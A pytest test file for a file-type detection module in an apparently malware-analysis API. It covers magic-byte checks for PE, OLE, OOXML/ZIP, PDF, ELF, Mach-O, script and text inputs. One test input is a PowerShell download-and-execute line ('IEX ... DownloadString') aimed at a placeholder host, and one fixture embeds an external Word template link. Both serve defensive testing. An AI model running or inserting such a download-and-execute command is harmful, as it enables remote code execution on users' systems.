"""Coverage for ``verdict_api.analyzers.detect``.

Each file-type branch gets at least:
- Positive: minimal-but-real magic for that type.
- Negative: a near-miss that should NOT classify as that type.

Plus boundary cases for the trickier disambiguations (CAFEBABE Java vs Mach-O,
MZ-without-PE, OOXML inside zip, %PDF later in the file).
"""
from __future__ import annotations

import io
import struct
import time
import zipfile

import pytest
from fastapi.testclient import TestClient

from verdict_api.analyzers.detect import detect
from verdict_api.main import app

# --------------------------------------------------------------------------- #
# Empty / trivial
# --------------------------------------------------------------------------- #


def test_empty_file_is_unknown_fallback():
    r = detect(b"")
    assert r.detected == "unknown"
    assert r.confidence == "fallback"
    assert r.magic_hex == ""


def test_random_bytes_classify_as_unknown():
    r = detect(b"\x00\x01\x02\x03\x04\x05" * 100)
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# PE
# --------------------------------------------------------------------------- #


def _make_minimal_pe() -> bytes:
    """Build the smallest PE that satisfies the detect() check: MZ at 0,
    valid e_lfanew at 0x3C pointing at 'PE\\0\\0'."""
    pe_offset = 0x80
    buf = bytearray(pe_offset + 4)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_offset)
    buf[pe_offset : pe_offset + 4] = b"PE\x00\x00"
    return bytes(buf)


def test_pe_detected():
    r = detect(_make_minimal_pe())
    assert r.detected == "pe"
    assert r.confidence == "certain"
    assert r.magic_hex.startswith("4d5a")  # "MZ" in hex


def test_mz_without_pe_signature_is_unknown():
    # MZ stub but no "PE\0\0" at e_lfanew → DOS-only, not a Windows PE.
    buf = bytearray(0x80)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x40)
    buf[0x40:0x44] = b"\x00\x00\x00\x00"  # zeros where PE\0\0 should be
    r = detect(bytes(buf))
    assert r.detected == "unknown"


def test_pe_with_bogus_e_lfanew_is_unknown():
    # e_lfanew points past the end of our truncated buffer.
    buf = bytearray(0x40)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0xFFFFFFFE)
    r = detect(bytes(buf))
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# OLE
# --------------------------------------------------------------------------- #


def test_ole_detected():
    r = detect(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    assert r.detected == "ole"
    assert r.confidence == "certain"


def test_one_off_ole_magic_is_unknown():
    # First byte wrong — OLE signature is strict.
    r = detect(b"\xd1\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    assert r.detected != "ole"


# --------------------------------------------------------------------------- #
# OOXML / generic zip
# --------------------------------------------------------------------------- #


def _make_ooxml_bytes() -> bytes:
    """Build a real (if tiny) OOXML structure: zip with [Content_Types].xml first."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("word/document.xml", "<doc/>")
    return buf.getvalue()


def test_ooxml_detected_from_content_types_marker():
    r = detect(_make_ooxml_bytes())
    assert r.detected == "ooxml"


def test_generic_zip_detected_when_no_ooxml_marker():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("readme.txt", "hi")
    r = detect(buf.getvalue())
    assert r.detected == "zip"


def test_empty_zip_marker_detected():
    # PK\x05\x06 is the End-of-Central-Directory header for an empty archive.
    r = detect(b"PK\x05\x06" + b"\x00" * 18)
    assert r.detected == "zip"


# --------------------------------------------------------------------------- #
# PDF
# --------------------------------------------------------------------------- #


def test_pdf_detected_at_offset_zero():
    r = detect(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n1 0 obj\n<<>>\nendobj\n")
    assert r.detected == "pdf"
    assert r.confidence == "certain"


def test_pdf_detected_with_leading_junk_marks_likely():
    # Smuggled PDF — header behind a fake BOM-ish prefix.
    payload = b"\x00\x00\x00garbage" + b"%PDF-1.7\n"
    r = detect(payload)
    assert r.detected == "pdf"
    assert r.confidence == "likely"  # smuggling-flavoured detection


def test_pdf_marker_beyond_1kb_is_not_pdf():
    payload = b"x" * 2048 + b"%PDF-1.7"
    r = detect(payload)
    assert r.detected != "pdf"


# --------------------------------------------------------------------------- #
# ELF
# --------------------------------------------------------------------------- #


def test_elf_detected():
    r = detect(b"\x7fELF" + b"\x02\x01\x01\x00" + b"\x00" * 64)
    assert r.detected == "elf"


# --------------------------------------------------------------------------- #
# Mach-O — including the CAFEBABE / Java disambiguation
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    "magic",
    [
        b"\xfe\xed\xfa\xce",
        b"\xce\xfa\xed\xfe",
        b"\xfe\xed\xfa\xcf",
        b"\xcf\xfa\xed\xfe",
    ],
)
def test_macho_classic_magics_detected(magic: bytes):
    r = detect(magic + b"\x00" * 64)
    assert r.detected == "macho"


def test_macho_fat_universal_detected_when_not_java_class():
    # FAT_MAGIC followed by nfat_arch = 2 (not a Java class major version)
    payload = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x02" + b"\x00" * 64
    r = detect(payload)
    assert r.detected == "macho"


def test_java_class_does_not_classify_as_macho():
    # CAFEBABE + minor=0, major=52 (Java 8) → must NOT be macho.
    payload = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x34" + b"\x00" * 64
    r = detect(payload)
    assert r.detected != "macho"
    assert r.detected == "unknown"  # we don't have a .class analyser yet


# --------------------------------------------------------------------------- #
# Scripts
# --------------------------------------------------------------------------- #


def test_shebang_detected_as_script():
    r = detect(b"#!/usr/bin/env python3\nprint('hi')\n")
    assert r.detected == "script"
    assert r.confidence == "likely"


def test_powershell_heuristic_detected_as_script():
    r = detect(b"param([string]$Target)\nWrite-Host hi\n")
    assert r.detected == "script"


def test_powershell_iex_heuristic_detected_as_script():
    r = detect(b"# malicious downloader\nIEX(New-Object Net.WebClient).DownloadString('http://x')\n")
    assert r.detected == "script"


# --------------------------------------------------------------------------- #
# Text
# --------------------------------------------------------------------------- #


def test_plain_text_detected():
    r = detect(b"Just a sentence in a plain UTF-8 document.\nLine 2.\n")
    assert r.detected == "text"
    assert r.confidence == "likely"


def test_utf8_bom_stripped_for_ratio():
    r = detect(b"\xef\xbb\xbfhello world from a BOM-prefixed file.\n")
    assert r.detected == "text"


def test_high_binary_ratio_is_unknown_not_text():
    # 50% printable / 50% binary — below threshold, classify unknown.
    payload = bytes(range(256))  # exactly 95/256 printable+whitespace
    r = detect(payload)
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# magic_hex always captured
# --------------------------------------------------------------------------- #


def test_magic_hex_is_first_16_bytes_in_hex():
    payload = bytes(range(16)) + b"\x00" * 100
    r = detect(payload)
    assert r.magic_hex == payload[:16].hex()
    assert len(r.magic_hex) == 32  # 16 bytes * 2 hex chars


# --------------------------------------------------------------------------- #
# Office detection comes from the ZIP directory, not the first 8 KB
# --------------------------------------------------------------------------- #

_CT = "[Content_Types].xml"
_REL = (
    '<Relationships><Relationship Id="r1" Target="http://example.com/t.dotm" '
    'TargetMode="External"/></Relationships>'
)


def _zip(*parts: tuple[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, body in parts:
            zf.writestr(name, body)
    return buf.getvalue()


def _padded_docx(pad: int, name: str = _CT) -> bytes:
    return _zip(
        ("pad.bin", b"A" * pad),
        (name, "<Types/>"),
        ("word/_rels/settings.xml.rels", _REL),
    )


def _run(data: bytes):
    warnings: list[str] = []
    return detect(data, warnings), warnings


@pytest.mark.parametrize("pad", [0, 8100, 8130, 8140, 8150, 8192, 100_000])
def test_content_types_is_found_wherever_it_lies(pad: int):
    r, warnings = _run(_padded_docx(pad))
    assert (r.detected, r.confidence, warnings) == ("ooxml", "certain", [])


def test_content_types_name_is_matched_without_case():
    assert _run(_padded_docx(9000, "[content_types].XML"))[0].detected == "ooxml"


@pytest.mark.parametrize("name", ["sub/[Content_Types].xml", "[Content_Types].xm"])
def test_large_zip_without_the_part_stays_zip(name: str):
    r, warnings = _run(_padded_docx(9000, name))
    assert (r.detected, warnings) == ("zip", [])


def test_empty_zip_is_decided():
    r, warnings = _run(b"PK\x05\x06" + b"\x00" * 18)
    assert (r.detected, warnings) == ("zip", [])


@pytest.mark.parametrize("cut", [1, 40, 200])
def test_truncated_zip_says_it_cannot_tell(cut: int):
    r, warnings = _run(_padded_docx(9000)[:-cut])
    assert (r.detected, r.confidence) == ("zip", "likely")
    assert len(warnings) == 1 and "Office analysis was not run" in warnings[0]


def test_truncated_office_file_with_the_name_up_front_is_still_analysed():
    r, warnings = _run(_padded_docx(0)[:-40])
    assert (r.detected, r.confidence) == ("ooxml", "likely")
    assert len(warnings) == 1 and "may be incomplete" in warnings[0]


def test_data_before_the_archive_does_not_hide_the_directory():
    r, warnings = _run(b"PK\x07\x08" + b"x" * 9000 + _padded_docx(9000))
    assert (r.detected, warnings) == ("ooxml", [])


def test_office_package_behind_other_data_is_reported():
    r, warnings = _run(b"just some text\n" * 10 + _padded_docx(0))
    assert r.detected != "ooxml"
    assert len(warnings) == 1 and "follows other data" in warnings[0]


def test_plain_zip_behind_other_data_is_reported_as_an_archive():
    warnings = _run(b"just some text\n" * 10 + _zip(("a.txt", "x")))[1]
    assert len(warnings) == 1 and "a ZIP archive follows" in warnings[0]


def _directory_only_zip(entries: int, last: bytes = b"") -> bytes:
    """A ZIP made of nothing but directory records, the cheapest hostile shape."""

    def record(name: bytes) -> bytes:
        head = b"PK\x01\x02" + b"\x00" * 24
        return head + struct.pack("<3H", len(name), 0, 0) + b"\x00" * 12 + name

    body = record(b"a") * entries + (record(last) if last else b"")
    count = min(entries, 0xFFFF)
    end = struct.pack("<4s4H2LH", b"PK\x05\x06", 0, 0, count, count, len(body), 4, 0)
    return b"PK\x03\x04" + body + end


def test_directory_walk_stops_at_its_limit_and_says_so():
    data = _directory_only_zip(500_000, _CT.encode())  # about 23 MiB
    started = time.perf_counter()
    r, warnings = _run(data)
    assert time.perf_counter() - started < 2.0
    assert r.detected == "zip"
    assert len(warnings) == 1 and "Office analysis was not run" in warnings[0]


@pytest.mark.parametrize("before,expected", [(99_999, "ooxml"), (100_000, "zip")])
def test_directory_limit_boundary(before: int, expected: str):
    assert _run(_directory_only_zip(before, _CT.encode()))[0].detected == expected


def test_zip64_directory_is_read():
    parts = [(f"{i}", b"") for i in range(66_000)]
    data = _zip(*parts, (_CT, "<Types/>"))
    assert b"PK\x06\x06" in data[-200:]  # it really is ZIP64
    assert _run(data)[0].detected == "ooxml"


@pytest.mark.parametrize("data", [
    _padded_docx(9000),
    b"PK\x07\x08" + _padded_docx(9000),
], ids=["padded", "spanned-marker"])
def test_route_reports_an_external_template_behind_padding(data: bytes):
    with TestClient(app) as client:
        body = client.post("/v1/analyze", files={"file": ("a.docx", data)}).json()
    assert body["file_type"]["detected"] == "ooxml"
    assert body["ole"]["external_relationships"] == ["http://example.com/t.dotm"]


def test_route_puts_an_undecided_zip_in_errors():
    with TestClient(app) as client:
        body = client.post(
            "/v1/analyze", files={"file": ("a.docx", _padded_docx(9000)[:-40])}
        ).json()
    assert any(e.startswith("detect: ") for e in body["errors"])


def test_truncated_office_file_reports_unchecked_external_targets():
    with TestClient(app) as client:
        body = client.post(
            "/v1/analyze", files={"file": ("a.docx", _padded_docx(0)[:-40])}
        ).json()
    assert any("external targets were not checked" in e for e in body["errors"])


# --------------------------------------------------------------------------- #
# The PE header may lie anywhere in the file
# --------------------------------------------------------------------------- #


def _pe_at(offset: int) -> bytes:
    """A PE that pefile parses, with its NT headers at ``offset`` (no sections)."""
    buf = bytearray(offset + 24 + 224)
    buf[:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, offset)
    buf[offset : offset + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, offset + 4, 0x14C, 0, 0, 0, 0, 224, 0x102)
    struct.pack_into("<H", buf, offset + 24, 0x10B)  # PE32
    return bytes(buf)


@pytest.mark.parametrize("offset", [0x40, 8188, 8192, 8196, 1_000_000])
def test_pe_header_is_found_wherever_it_lies(offset: int):
    r, warnings = _run(_pe_at(offset))
    assert (r.detected, r.confidence, warnings) == ("pe", "certain", [])


@pytest.mark.parametrize("length,expected", [(9004, "pe"), (9003, "unknown")])
def test_pe_signature_must_lie_wholly_inside_the_file(length: int, expected: str):
    assert _run(_pe_at(9000)[:length])[0].detected == expected


@pytest.mark.parametrize("data", [
    b"MZ",  # too short to hold e_lfanew
    b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 0xFFFFFFFE),  # past the end
    b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 9000) + b"\x00" * 10_000,  # nothing there
    b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 4) + b"\x00" * 64,  # inside the DOS header
], ids=["short", "past-end", "no-signature", "low-offset"])
def test_mz_without_a_readable_pe_header_says_so(data: bytes):
    r, warnings = _run(data)
    assert r.detected == "unknown"
    assert warnings == [
        "detect: MZ file with no readable PE header; PE analysis was not run"
    ]


def test_non_mz_file_gets_no_pe_warning():
    assert _run(b"ZM" + b"\x00" * 100)[1] == []


def test_route_analyses_a_pe_with_a_distant_header():
    data = _pe_at(20 * 1024 * 1024)
    with TestClient(app) as client:
        started = time.perf_counter()
        body = client.post("/v1/analyze", files={"file": ("a.exe", data)}).json()
    assert body["file_type"]["detected"] == "pe"
    assert body["pe"]["machine"] == "i386"
    assert time.perf_counter() - started < 20


@pytest.mark.parametrize("prefix,kind", [
    (b"%PDF-1.7\n", "pdf"),
    (b"\x7fELF" + b"\0" * 60, "elf"),
    (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 504, "ole"),
    (_make_minimal_pe(), "pe"),
], ids=["pdf", "elf", "ole", "pe"])
def test_an_office_package_behind_another_type_is_noted(prefix: bytes, kind: str):
    warnings: list[str] = []
    result = detect(prefix + _zip((_CT, "<Types/>")), warnings)
    assert result.detected == kind
    assert [w for w in warnings if "follows other data" in w]


def test_the_part_name_alone_is_not_noted():
    warnings: list[str] = []
    detect(b"%PDF-1.7\n[Content_Types].xml\n%%EOF\n", warnings)
    assert warnings == []


@pytest.mark.parametrize("data", [
    b"\xff\xfe" + "κήπος".encode("utf-16-le"),
    "é".encode() * 5000,
], ids=["utf-16", "cut-head"])
def test_unicode_text_is_text(data):
    assert detect(data).detected == "text"


@pytest.mark.parametrize("data", [
    "κήπος".encode() + b"\x00", b"\xc3\x28" * 50, "é".encode()[:1],
], ids=["control", "bad-utf-8", "cut-character"])
def test_bytes_that_are_not_unicode_text_are_not(data):
    assert detect(data).detected == "unknown"
